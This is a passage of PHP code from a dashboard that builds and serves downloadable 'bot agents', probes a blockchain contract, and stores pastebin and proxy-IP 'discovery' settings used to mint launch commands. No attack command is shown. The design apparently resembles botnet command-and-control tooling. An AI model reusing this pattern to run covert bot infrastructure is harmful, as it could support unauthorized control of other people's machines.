        $GLOBALS['BOT_AGENT_WORKER_ALLOW_WEB'] = true;
        bot_agent_build_worker_run();
    }
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_chain_probe') {
    header('Content-Type: application/json; charset=utf-8');
    $chainFile = CFMD_ROOT . '/app/src/chain.php';
    if (is_file($chainFile)) {
        require_once $chainFile;
    }
    $addr = strtolower(trim((string)($_POST['contract'] ?? '')));
    if (!function_exists('chain_probe_addr')) {
        echo json_encode(['ok' => 0, 'error' => 'no chain']);
        exit;
    }
    echo json_encode(chain_probe_addr($addr), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bot_chain_sol') {
    $sol = CFMD_ROOT . '/deploy/PublicLabel.sol';
    if (!is_file($sol)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'missing';
        exit;
    }
    header('Content-Type: text/plain; charset=UTF-8');
    header('Content-Disposition: attachment; filename="PublicLabel.sol"');
    header('X-Content-Type-Options: nosniff');
    readfile($sol);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bot_agent_download') {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_GET['token'] ?? '');
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        http_response_code(403);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'forbidden';
        exit;
    }
    require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool) {
        http_response_code(404);
        echo 'not found';
        exit;
    }
    bot_agent_serve_download($pdo, $pool, (string)($_GET['tag'] ?? ''));
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_save_discovery') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $tg = (int)$dashUser['tg_id'];
    if (!bot_subscription_active($pdo, $tg, dash_is_admin($dashUser))) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    $paste = normalize_pastebin_raw_url((string)($_POST['discovery_paste_url'] ?? ''));
    $rawIps = (string)($_POST['discovery_proxy_ips'] ?? '');
    $ips = bot_parse_discovery_proxy_ips($rawIps);
    $ips = array_values(array_filter($ips, static fn($ip) => cfmd_ip_is_public((string)$ip)));
    if ($rawIps !== '' && trim($rawIps) !== '[]' && !$ips) {
        echo json_encode(['ok' => 0, 'error' => 'bad_ips']);
        exit;
    }
    $enc = bot_encode_discovery_proxy_ips($ips);
    $pdo->prepare("UPDATE bots SET discovery_paste_url = ?, discovery_proxy_ips = ? WHERE token = ?")
        ->execute([$paste, $enc, $token]);
    dash_audit($pdo, $dashUser, 'bot_discovery_set', $token);
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $pool = $st->fetch(PDO::FETCH_ASSOC) ?: [];
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $cmd = $path !== '' ? bot_mint_launch_command($pdo, $token, $path) : '';
    $discovery = $pool ? bot_pool_discovery_meta($pdo, $pool, $token) : null;
    echo json_encode([
        'ok' => 1,
        'launch_command' => $cmd,
        'discovery' => $discovery,
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}
